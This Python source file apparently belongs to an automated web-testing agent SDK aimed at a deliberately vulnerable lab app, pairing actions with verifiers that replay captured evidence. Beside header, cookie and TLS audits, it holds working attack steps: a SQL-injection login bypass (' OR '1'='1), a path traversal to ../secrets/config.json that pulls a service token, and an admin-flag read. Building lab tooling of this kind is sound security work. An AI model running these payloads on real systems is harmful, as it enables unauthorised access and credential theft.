"""Web capability pack: HTTP recon, auth bypass, path traversal, admin flag.

The pack is a reference implementation of the SDK.  It shows the division of
labour the project is built on:

* the **adapter** makes requests and reports what it saw (request, response,
  replay specification, output values);
* the **verifiers** decide whether what was seen actually proves the fact.  In
  particular ``web.session.proven`` does not trust the login response: it replays
  the capture and then checks that the issued cookie really authorises
  ``/admin``.  The decoy endpoint in the lab returns ``200 OK`` and a cookie, and
  is refuted for exactly that reason.
"""

from __future__ import annotations

import json
import re
import threading
from typing import Any, Mapping, Sequence
from urllib.parse import urlencode, urljoin, urlsplit

from ..kernel.actions import Action, Risk
from ..kernel.errors import ExecutionError
from ..kernel.evidence import normalise_http, normalise_tls
from ..kernel.facts import ArgSpec, FactPattern, FactType
from ..kernel.transport import tls_weaknesses
from ..kernel.verifiers import (
    Check,
    ReplayContext,
    Verification,
    VerifierRegistry,
    decide,
    observed_args,
    replay_check,
)
from .base import ActionResult, CapabilityPack, PackContext

__all__ = ["WebPack", "WebAdapter", "WEB_FACT_TYPES", "WEB_ACTIONS", "PACK_ID"]

PACK_ID = "web"
_TITLE_RE = re.compile(r"<title>(?P<title>[^<]{0,200})</title>", re.IGNORECASE)
_FLAG_RE = re.compile(r"HEX\{[A-Za-z0-9_]+\}")
_SQLI_PAYLOAD = "' OR '1'='1"


WEB_FACT_TYPES: tuple[FactType, ...] = (
    FactType(
        "web",
        "target",
        (ArgSpec("url", "url"),),
        doc="A web target handed to the agent by the operator or discovered",
        severity="info",
    ),
    FactType(
        "web",
        "http_service",
        (ArgSpec("url", "url"), ArgSpec("title", "text")),
        doc="An HTTP service that answered with a readable page",
        severity="low",
    ),
    FactType(
        "web",
        "authenticated_session",
        (ArgSpec("url", "url"), ArgSpec("principal", "principal")),
        doc="A session that actually authorises privileged web functionality",
        severity="high",
    ),
    FactType(
        "web",
        "file_read",
        (ArgSpec("url", "url"), ArgSpec("path", "path")),
        doc="A file outside the web root that the application returned",
        severity="medium",
    ),
    FactType(
        "web",
        "tls_certificate",
        (ArgSpec("url", "url"), ArgSpec("subject", "text"), ArgSpec("not_after", "text")),
        doc="The certificate a TLS endpoint presents",
        severity="info",
    ),
    FactType(
        "web",
        "tls_weak",
        (ArgSpec("url", "url"), ArgSpec("reason", "text")),
        doc="A TLS endpoint whose certificate or protocol is weak",
        severity="medium",
    ),
    FactType(
        "web",
        "insecure_cookie",
        (ArgSpec("url", "url"), ArgSpec("name", "text"), ArgSpec("missing", "text")),
        doc="A cookie issued without Secure/HttpOnly/SameSite",
        severity="medium",
    ),
    FactType(
        "web",
        "missing_headers",
        (ArgSpec("url", "url"), ArgSpec("names", "text")),
        doc="Response omits recommended security headers (comma separated, sorted)",
        severity="medium",
    ),
    FactType(
        "web",
        "admin_flag",
        (ArgSpec("url", "url"), ArgSpec("value", "text")),
        doc="The lab's proof-of-access marker inside the admin area",
        severity="critical",
    ),
)


#: cookie name the lab issues for an authenticated session (see the lab web app);
#: anything else a login endpoint hands back is not a session and is not kept
_SESSION_COOKIE_PREFIX = "hex_session"

#: recommended response headers checked by ``web.security_headers``
RECOMMENDED_HEADERS = (
    "content-security-policy",
    "x-content-type-options",
    "x-frame-options",
    "referrer-policy",
    "permissions-policy",
    "strict-transport-security",  # https only
)


def missing_security_headers(headers: Mapping[str, str], url: str) -> list[str]:
    """Which recommended headers are absent, sorted and deterministic.

    HSTS is only expected over TLS, so plain-HTTP targets are not penalised for
    omitting it (and a finding never claims otherwise).
    """
    present = {str(k).lower() for k in headers}
    https = str(url).lower().startswith("https://")
    return sorted(
        name
        for name in RECOMMENDED_HEADERS
        if name not in present and (name != "strict-transport-security" or https)
    )


#: attributes a session cookie must carry, in the order a report should list them
COOKIE_ATTRIBUTES = ("secure", "httponly", "samesite")


def worst_cookie(set_cookie_headers: Sequence[str]) -> tuple[str, list[str]]:
    """The cookie with the most missing attributes (deterministic on ties).

    Returns ``(name, missing)``.  A page that sets no cookie yields ``("", [])``,
    and the action then cannot ground a fact - "no cookie to audit" is not a
    finding, it is the absence of one.
    """
    best = ("", [])
    for header in set_cookie_headers:
        parts = [p.strip() for p in str(header).split(";")]
        if not parts or "=" not in parts[0]:
            continue
        name = parts[0].split("=", 1)[0].strip()
        lowered = {p.split("=", 1)[0].strip().lower() for p in parts[1:]}
        missing = [attr for attr in COOKIE_ATTRIBUTES if attr not in lowered]
        if len(missing) > len(best[1]):
            best = (name, missing)
    return best


WEB_ACTIONS: tuple[Action, ...] = (
    Action(
        id="web.recon",
        domain="web",
        pack=PACK_ID,
        summary="Fetch the landing page and record the service title",
        preconditions=(FactPattern("web", "target", ("$url",)),),
        effects=(FactPattern("web", "http_service", ("$url", "$title")),),
        params=(ArgSpec("url", "url"),),
        verifier="web.recon.proven",
        risk=Risk.LOW,
        cost=1.0,
        tags=("recon",),
    ),
    Action(
        id="web.session_guess",
        domain="web",
        pack=PACK_ID,
        summary="Try the legacy login endpoint and adopt whatever cookie it returns",
        preconditions=(FactPattern("web", "http_service", ("$url", "$title")),),
        effects=(FactPattern("web", "authenticated_session", ("$url", "$principal")),),
        params=(ArgSpec("url", "url"),),
        verifier="web.session.proven",
        risk=Risk.LOW,
        cost=1.0,
        tags=("auth", "decoy"),
    ),
    Action(
        id="web.login_bypass",
        domain="web",
        pack=PACK_ID,
        summary="Authenticate with a SQL-injection payload against /login",
        preconditions=(FactPattern("web", "http_service", ("$url", "$title")),),
        effects=(FactPattern("web", "authenticated_session", ("$url", "$principal")),),
        params=(ArgSpec("url", "url"),),
        verifier="web.session.proven",
        risk=Risk.MEDIUM,
        cost=2.0,
        tags=("auth", "injection"),
    ),
    Action(
        id="web.path_traversal",
        domain="web",
        pack=PACK_ID,
        summary="Read ../secrets/config.json through the file endpoint",
        preconditions=(
            FactPattern("web", "authenticated_session", ("$url", "$session_principal")),
        ),
        effects=(
            FactPattern("identity", "credential", ("$ops_principal", "$secret")),
            FactPattern("web", "file_read", ("$url", "secrets/config.json")),
        ),
        params=(ArgSpec("url", "url"),),
        verifier="web.traversal.proven",
        risk=Risk.MEDIUM,
        cost=2.0,
        tags=("disclosure", "pivot"),
    ),
    Action(
        id="web.security_headers",
        domain="web",
        pack=PACK_ID,
        summary="Fetch the page and record which security headers it omits",
        preconditions=(FactPattern("web", "target", ("$url",)),),
        effects=(FactPattern("web", "missing_headers", ("$url", "$names")),),
        params=(ArgSpec("url", "url"),),
        verifier="web.headers.proven",
        risk=Risk.LOW,
        cost=1.0,
        tags=("recon", "hardening"),
    ),
    Action(
        id="web.cookie_flags",
        domain="web",
        pack=PACK_ID,
        summary="Fetch the landing page and audit the cookie attributes it sets",
        preconditions=(FactPattern("web", "target", ("$url",)),),
        effects=(FactPattern("web", "insecure_cookie", ("$url", "$name", "$missing")),),
        params=(ArgSpec("url", "url"),),
        verifier="web.cookies.proven",
        risk=Risk.LOW,
        cost=1.0,
        tags=("hardening", "session"),
    ),
    Action(
        id="web.tls_inspect",
        domain="web",
        pack=PACK_ID,
        summary="Read the certificate an https target presents (never trusted, only reported)",
        preconditions=(FactPattern("web", "target", ("$url",)),),
        effects=(FactPattern("web", "tls_certificate", ("$url", "$subject", "$not_after")),),
        params=(ArgSpec("url", "url"),),
        verifier="web.tls.proven",
        risk=Risk.LOW,
        cost=1.0,
        tags=("recon", "tls"),
    ),
    Action(
        id="web.tls_weak",
        domain="web",
        pack=PACK_ID,
        summary="Report an expired, self-signed or legacy-protocol TLS endpoint",
        preconditions=(FactPattern("web", "target", ("$url",)),),
        effects=(FactPattern("web", "tls_weak", ("$url", "$reason")),),
        params=(ArgSpec("url", "url"),),
        verifier="web.tls.weak.proven",
        risk=Risk.LOW,
        cost=1.0,
        tags=("hardening", "tls"),
    ),
    Action(
        id="web.admin_flag",
        domain="web",
        pack=PACK_ID,
        summary="Read /admin/flag with the session",
        preconditions=(
            FactPattern("web", "authenticated_session", ("$url", "$principal")),
        ),
        effects=(FactPattern("web", "admin_flag", ("$url", "$value")),),
        params=(ArgSpec("url", "url"),),
        verifier="web.flag.proven",
        risk=Risk.MEDIUM,
        cost=1.0,
        tags=("objective",),
    ),
)


# --------------------------------------------------------------------------- #
# adapter
# --------------------------------------------------------------------------- #


class WebAdapter:
    """Executes web actions and can replay any HTTP exchange it produced."""

    pack_id = PACK_ID

    def __init__(self, ctx: PackContext) -> None:
        self.ctx = ctx
        self.http = ctx.http
        # Sessions are adapter state, keyed by origin, and shared by every worker:
        # the pool calls this adapter concurrently, so it is written under a lock
        # and only a real session cookie may replace an existing one.  Storing any
        # ``set-cookie`` at all would let the ``web.session_guess`` decoy (which the
        # lab answers with a useless legacy cookie) clobber the session that
        # ``web.login_bypass`` just earned - a race that silently turns a provable
        # finding into an inconclusive one.
        self._lock = threading.RLock()
        self.sessions: dict[str, tuple[str, str]] = {}

    # -- plumbing ---------------------------------------------------------- #

    def execute(self, action_id: str, bindings: Mapping[str, str]) -> ActionResult:
        if action_id == "web.recon":
            return self._recon(bindings)
        if action_id in {"web.login_bypass", "web.session_guess"}:
            return self._login(action_id, bindings)
        if action_id == "web.path_traversal":
            return self._traversal(bindings)
        if action_id == "web.security_headers":
            return self._security_headers(bindings)
        if action_id == "web.admin_flag":
            return self._admin_flag(bindings)
        if action_id == "web.cookie_flags":
            return self._cookie_flags(bindings)
        if action_id in {"web.tls_inspect", "web.tls_weak"}:
            return self._tls(action_id, bindings)
        raise ValueError(f"web pack cannot execute {action_id}")

    def replay(self, spec: Mapping[str, Any]) -> Mapping[str, Any]:
        if spec.get("kind") == "tls":
            info = self._handshake(str(spec["url"]))
            return {"request": {"kind": "tls", "url": str(spec["url"])}, "response": info}
        if spec.get("kind") != "http":
            raise ValueError(f"web pack cannot replay kind {spec.get('kind')!r}")
        request, response, _ = self._exchange(
            str(spec["method"]),
            str(spec["url"]),
            body=spec.get("body") or None,
            headers=dict(spec.get("headers") or {}),
            action="replay",
        )
        return {"request": request, "response": response}

    def _exchange(
        self,
        method: str,
        url: str,
        *,
        body: str | None = None,
        headers: Mapping[str, str] | None = None,
        action: str = "web",
    ):
        headers = dict(headers or {})
        resp = self.http.request(
            method,
            url,
            content=body.encode() if body else None,
            headers=headers,
            agent_action=f"{PACK_ID}.{action}",
        )
        request = {
            "kind": "http",
            "method": method.upper(),
            "url": url,
            "headers": dict(sorted((k.lower(), v) for k, v in headers.items())),
            "body": body or "",
        }
        response = normalise_http(
            status=resp.status_code,
            headers=resp.headers.multi_items(),
            body=resp.text,
        )
        return request, response, resp

    def _result(self, request, response, *, method, url, body, headers, outputs, resp, detail="") -> ActionResult:
        return ActionResult(
            kind="http_exchange",
            request=request,
            response=response,
            replay={
                "kind": "http",
                "targets": [{"kind": "url", "value": url}],
                "method": method.upper(),
                "url": url,
                "headers": dict(headers or {}),
                "body": body or "",
            },
            outputs=outputs,
            detail=detail,
        )

    @staticmethod
    def _base(url: str) -> str:
        parts = urlsplit(url)
        return f"{parts.scheme}://{parts.netloc}/"

    def _cookie_header(self, base: str) -> dict[str, str]:
        with self._lock:
            token = self.sessions.get(base)
        if token is None:
            raise ExecutionError(
                f"no session for {base}: the login this action depends on did not "
                f"establish one (its precondition is a proven fact, but the endpoint "
                f"granted no usable session cookie)"
            )
        name, value = token
        return {"cookie": f"{name}={value}"}

    def _remember_session(self, base: str, cookie: str) -> str:
        """Record a *session* cookie; return the principal the endpoint named."""
        name, _, rest = cookie.partition("=")
        name = name.strip()
        value = rest.split(";", 1)[0]
        if not cookie or not name.startswith(_SESSION_COOKIE_PREFIX):
            return ""
        with self._lock:
            self.sessions[base] = (name, value)
        return name

    # -- actions ----------------------------------------------------------- #

    def _recon(self, bindings: Mapping[str, str]) -> ActionResult:
        url = bindings["url"]
        request, response, resp = self._exchange("GET", url, action="recon")
        match = _TITLE_RE.search(resp.text)
        title = match.group("title").strip() if match else ""
        return self._result(
            request, response, method="GET", url=url, body=None, headers=None,
            outputs={"title": title}, resp=resp,
        )

    def _security_headers(self, bindings: Mapping[str, str]) -> ActionResult:
        url = bindings["url"]
        request, response, _ = self._exchange("GET", url, action="security_headers")
        missing = missing_security_headers(response.get("headers", {}), url)
        return self._result(
            request,
            response,
            method="GET",
            url=url,
            body=None,
            headers=None,
            outputs={"names": ",".join(missing) or "none"},
            resp=None,
            detail=f"{len(missing)} recommended header(s) missing",
        )

    def _login(self, action_id: str, bindings: Mapping[str, str]) -> ActionResult:
        url = bindings["url"]
        base = self._base(url)
        if action_id == "web.login_bypass":
            target = urljoin(base, "login")
            body = urlencode({"username": _SQLI_PAYLOAD, "password": "x"})
            headers = {"content-type": "application/x-www-form-urlencoded"}
        else:
            target = urljoin(base, "legacy-login?user=admin")
            body = None
            headers = {}
        request, response, resp = self._exchange(
            "POST" if body else "GET", target, body=body, headers=headers, action=action_id
        )
        cookie = response.get("headers", {}).get("set-cookie", "")
        principal = ""
        if cookie:
            # the endpoint names the principal whether or not the cookie it hands
            # back is a real session; the verifier decides that, the adapter only
            # reports what the response said
            try:
                principal = str(json.loads(resp.text).get("user", "") or "")
            except (ValueError, AttributeError):
                principal = ""
            self._remember_session(base, cookie)
        return self._result(
            request, response, method="POST" if body else "GET", url=target, body=body,
            headers=headers, outputs={"principal": principal}, resp=resp,
            detail=f"cookie from {base}: {'present' if cookie else 'absent'}",
        )

    def _traversal(self, bindings: Mapping[str, str]) -> ActionResult:
        url = bindings["url"]
        base = self._base(url)
        headers = self._cookie_header(base)
        target = urljoin(base, "files?path=../secrets/config.json")
        request, response, resp = self._exchange("GET", target, headers=headers, action="traversal")
        try:
            data = json.loads(resp.text)
        except ValueError:
            data = {}
        return self._result(
            request, response, method="GET", url=target, body=None, headers=headers,
            outputs={
                "ops_principal": str(data.get("principal", "")),
                "secret": str(data.get("token", "")),
            },
            resp=resp,
        )

    def _handshake(self, url: str) -> dict:
        """One TLS inspection, normalised into a stable, hashable record."""
        if self.ctx.tls is None:  # pragma: no cover - always wired by Runtime
            raise ExecutionError("no TLS transport is configured on this runtime")
        if not str(url).lower().startswith("https://"):
            raise ExecutionError(f"tls inspection needs an https target, got {url!r}")
        return normalise_tls(self.ctx.tls.inspect(url, agent_action="web.tls"))

    def _cookie_flags(self, bindings: Mapping[str, str]) -> ActionResult:
        url = bindings["url"]
        request, response, resp = self._exchange("GET", url, action="cookies")
        raw = [v for k, v in resp.headers.multi_items() if k.lower() == "set-cookie"]
        name, missing = worst_cookie(raw)
        if not raw:
            raise ExecutionError("the response set no cookie, so there is nothing to audit")
        if not missing:
            raise ExecutionError(
                f"cookie {name!r} carries Secure, HttpOnly and SameSite; not a finding"
            )
        return self._result(
            request,
            response,
            method="GET",
            url=url,
            body=None,
            headers={},
            outputs={"name": name, "missing": ",".join(missing)},
            resp=resp,
            detail=f"{len(raw)} cookie(s) seen",
        )

    def _tls(self, action_id: str, bindings: Mapping[str, str]) -> ActionResult:
        url = bindings["url"]
        info = self._handshake(url)
        reasons = tls_weaknesses(info)
        outputs: dict[str, str] = {}
        if action_id == "web.tls_inspect":
            subject = str(info.get("subject", ""))
            if not subject:  # unreadable certificate: nothing provable here
                raise ExecutionError("the TLS endpoint presented no decodable certificate")
            outputs = {"subject": subject, "not_after": str(info.get("not_after", ""))}
        else:
            if not reasons:
                raise ExecutionError(
                    "the TLS endpoint is not weak (certificate valid, modern protocol)"
                )
            outputs = {"reason": reasons[0]}
        return ActionResult(
            kind="tls_handshake",
            request={"kind": "tls", "url": url},
            response=info,
            replay={"kind": "tls", "targets": [{"kind": "url", "value": url}], "url": url},
            outputs=outputs,
            detail=", ".join(reasons) if reasons else "no weaknesses detected",
        )

    def _admin_flag(self, bindings: Mapping[str, str]) -> ActionResult:
        url = bindings["url"]
        base = self._base(url)
        headers = self._cookie_header(base)
        target = urljoin(base, "admin/flag")
        request, response, resp = self._exchange("GET", target, headers=headers, action="admin_flag")
        try:
            data = json.loads(resp.text)
        except ValueError:
            data = {}
        return self._result(
            request, response, method="GET", url=target, body=None, headers=headers,
            outputs={"value": str(data.get("flag", ""))}, resp=resp,
        )


# --------------------------------------------------------------------------- #
# verifiers
# --------------------------------------------------------------------------- #


def _base_from(evidence) -> str:
    url = str(evidence.replay.get("url", ""))
    parts = urlsplit(url)
    return f"{parts.scheme}://{parts.netloc}"


def _json_body(evidence) -> dict:
    excerpt = str(evidence.response.get("body_excerpt", ""))
    try:
        return json.loads(excerpt)
    except ValueError:
        return {}


def _register_web_verifiers(registry: VerifierRegistry) -> None:
    @registry.register("web.cookies.proven", version="1", kinds=["http_exchange"])
    def _cookies(evidence, ctx: ReplayContext) -> Verification:
        """A cookie-attribute claim, re-derived from the captured header.

        The fact names the cookie and what it lacks; the verifier recomputes that
        from the capture rather than trusting the adapter, so a pack bug cannot
        invent a finding.
        """
        args = observed_args(evidence, "web:insecure_cookie") or ["", "", ""]
        captured = str(evidence.response.get("headers", {}).get("set-cookie", ""))
        name, missing = worst_cookie([captured])
        claimed = args[2] if len(args) > 2 else ""
        checks = [
            replay_check(ctx),
            Check("cookie_seen", bool(captured), "the response set a cookie"),
            Check(
                "name_matches_capture",
                bool(args[1]) and args[1] == name,
                f"cookie {args[1]!r} is the one in the capture ({name!r})",
            ),
            Check(
                "missing_matches_capture",
                (",".join(missing) or "none") == claimed,
                f"attributes missing in the capture: {missing}",
            ),
            Check("not_nothing_missing", bool(missing), "the cookie really lacks hardening"),
        ]
        return decide(
            checks,
            verifier_id="web.cookies.proven",
            verifier_version="1",
            evidence=evidence,
            success=f"cookie {name or '?'} is issued without {', '.join(missing)}",
            refuted="the captured cookie carries the attributes it was claimed to lack",
            replayed=ctx.replay_match,
        )

    @registry.register("web.tls.proven", version="1", kinds=["tls_handshake"])
    def _tls_cert(evidence, ctx: ReplayContext) -> Verification:
        """The endpoint presents the certificate the fact names."""
        args = observed_args(evidence, "web:tls_certificate") or ["", "", ""]
        captured = evidence.response
        checks = [
            replay_check(ctx),
            Check("handshake_ok", bool(captured.get("protocol")), "a TLS session completed"),
            Check(
                "subject_matches_capture",
                bool(args[1]) and args[1] == str(captured.get("subject", "")),
                f"subject {args[1]!r} is what the endpoint presented",
            ),
            Check(
                "not_after_matches_capture",
                bool(args[2]) and args[2] == str(captured.get("not_after", "")),
                f"expiry {args[2]!r} is what the certificate says",
            ),
        ]
        return decide(
            checks,
            verifier_id="web.tls.proven",
            verifier_version="1",
            evidence=evidence,
            success=f"certificate for {args[1]} expires {args[2]}",
            refuted="the presented certificate does not match the claim",
            replayed=ctx.replay_match,
        )

    @registry.register("web.tls.weak.proven", version="1", kinds=["tls_handshake"])
    def _tls_weak(evidence, ctx: ReplayContext) -> Verification:
        """The weakness is a property of the endpoint, not of the moment."""
        args = observed_args(evidence, "web:tls_weak") or ["", ""]
        claimed = args[1] if len(args) > 1 else ""
        observed = tls_weaknesses(evidence.response)
        checks = [
            replay_check(ctx),
            Check(
                "weakness_in_capture",
                bool(observed),
                f"weaknesses observed now: {list(observed) or 'none'}",
            ),
            Check(
                "claim_matches_capture",
                claimed in observed,
                f"claimed weakness {claimed!r} is in the capture",
            ),
        ]
        return decide(
            checks,
            verifier_id="web.tls.weak.proven",
            verifier_version="1",
            evidence=evidence,
            success=f"TLS endpoint is weak: {claimed}",
            refuted="the endpoint's TLS configuration does not show that weakness",
            replayed=ctx.replay_match,
        )

    @registry.register("web.recon.proven", version="1", kinds=["http_exchange"])
    def _recon(evidence, ctx: ReplayContext) -> Verification:
        """A page that identifies itself, reproduced on replay."""
        args = observed_args(evidence, "web:http_service") or ["", ""]
        body = str(evidence.response.get("body_excerpt", ""))
        checks = [
            replay_check(ctx),
            Check("status_200", evidence.response.get("status") == 200, f"status {evidence.response.get('status')}"),
            Check("title_present", bool(_TITLE_RE.search(body)), "response carries a <title> element"),
            Check("title_matches", bool(args[1]) and args[1] in body, f"title {args[1]!r} appears in the page"),
        ]
        return decide(
            checks,
            verifier_id="web.recon.proven",
            verifier_version="1",
            evidence=evidence,
            success="landing page captured and reproduced",
            refuted="claim of an identifiable HTTP service is not supported",
            replayed=ctx.replay_match,
        )

    @registry.register("web.session.proven", version="1", kinds=["http_exchange"])
    def _session(evidence, ctx: ReplayContext) -> Verification:
        """Authorisation, not a status code: replay, then use the cookie on /admin."""
        origin = _base_from(evidence)
        cookie = str(evidence.response.get("headers", {}).get("set-cookie", ""))
        checks = [replay_check(ctx)]
        checks.append(
            Check(
                "session_cookie_issued",
                cookie.startswith("hex_session="),
                f"set-cookie: {cookie.split(';')[0] if cookie else 'none'}",
            )
        )
        authorised = False
        detail = "no session cookie to test"
        if cookie.startswith("hex_session="):
            token = cookie.split(";", 1)[0]
            probe = ctx.probe(
                {
                    "kind": "http",
                    "targets": [{"kind": "url", "value": origin + "/admin"}],
                    "method": "GET",
                    "url": origin + "/admin",
                    "headers": {"cookie": token},
                    "body": "",
                }
            )
            response = probe.get("response", {})
            authorised = response.get("status") == 200 and "admin console" in str(
                response.get("body_excerpt", "")
            )
            detail = f"/admin with the cookie returned {response.get('status')}"
        checks.append(Check("admin_authorised", authorised, detail))
        return decide(
            checks,
            verifier_id="web.session.proven",
            verifier_version="1",
            evidence=evidence,
            success="the issued session really authorises /admin",
            refuted="the endpoint did not grant a usable authenticated session",
            replayed=ctx.replay_match,
        )

    @registry.register("web.traversal.proven", version="1", kinds=["http_exchange"])
    def _traversal(evidence, ctx: ReplayContext) -> Verification:
        """A real file disclosure: JSON config with a token that leaves the web root."""
        args = observed_args(evidence, "identity:credential") or ["", ""]
        data = _json_body(evidence)
        token = str(data.get("token", ""))
        checks = [
            replay_check(ctx),
            Check("status_200", evidence.response.get("status") == 200, f"status {evidence.response.get('status')}"),
            Check("escaped_web_root", bool(data.get("service")), "body is the config file, not a public page"),
            Check("token_present", len(token) >= 8, "config carries a service token"),
            Check("token_matches_fact", token == args[1], "the token in the evidence is the one in the fact"),
        ]
        return decide(
            checks,
            verifier_id="web.traversal.proven",
            verifier_version="1",
            evidence=evidence,
            success="a file outside the web root was disclosed, including a usable token",
            refuted="no file disclosure: the response is not the escaped config file",
            replayed=ctx.replay_match,
        )

    @registry.register("web.headers.proven", version="1", kinds=["http_exchange"])
    def _headers(evidence, ctx: ReplayContext) -> Verification:
        """A header-omission claim: the capture must show the headers missing."""
        args = observed_args(evidence, "web:missing_headers") or ["", ""]
        url = args[0] if args else str(evidence.request.get("url", ""))
        claimed = args[1] if len(args) > 1 else ""
        captured = str(evidence.response.get("headers", {}))
        computed = missing_security_headers(evidence.response.get("headers", {}), url)
        checks = [
            replay_check(ctx),
            Check(
                "claim_matches_capture",
                (",".join(computed) or "none") == claimed,
                f"captured response implies {computed or 'none'}",
            ),
            Check(
                "not_nothing_missing",
                bool(computed),
                "the target really omits at least one recommended header",
            ),
        ]
        return decide(
            checks,
            verifier_id="web.headers.proven",
            verifier_version="1",
            evidence=evidence,
            success=f"missing headers reproduced: {captured}",
            refuted="the target sends the recommended headers; nothing to report",
            replayed=ctx.replay_match,
        )

    @registry.register("web.flag.proven", version="1", kinds=["http_exchange"])
    def _flag(evidence, ctx: ReplayContext) -> Verification:
        args = observed_args(evidence, "web:admin_flag") or ["", ""]
        data = _json_body(evidence)
        value = str(data.get("flag", ""))
        checks = [
            replay_check(ctx),
            Check("status_200", evidence.response.get("status") == 200, f"status {evidence.response.get('status')}"),
            Check("flag_shape", bool(_FLAG_RE.fullmatch(value)), f"flag {value[:12]!r}"),
            Check("flag_matches_fact", value == args[1], "the flag in the evidence is the one in the fact"),
        ]
        return decide(
            checks,
            verifier_id="web.flag.proven",
            verifier_version="1",
            evidence=evidence,
            success="the admin area returned the realm flag",
            refuted="the admin area did not return a flag",
            replayed=ctx.replay_match,
        )


class WebPack(CapabilityPack):
    id = PACK_ID
    name = "Web application testing"
    version = "0.1.0"
    domains = ("web",)
    description = (
        "HTTP recon, session acquisition, path traversal disclosure and admin-area "
        "access against a deliberately vulnerable lab application."
    )

    def fact_types(self) -> tuple[FactType, ...]:
        return WEB_FACT_TYPES

    def actions(self) -> tuple[Action, ...]:
        return WEB_ACTIONS

    def register_verifiers(self, registry: VerifierRegistry) -> None:
        _register_web_verifiers(registry)

    def make_adapter(self, ctx: PackContext) -> WebAdapter:
        return WebAdapter(ctx)
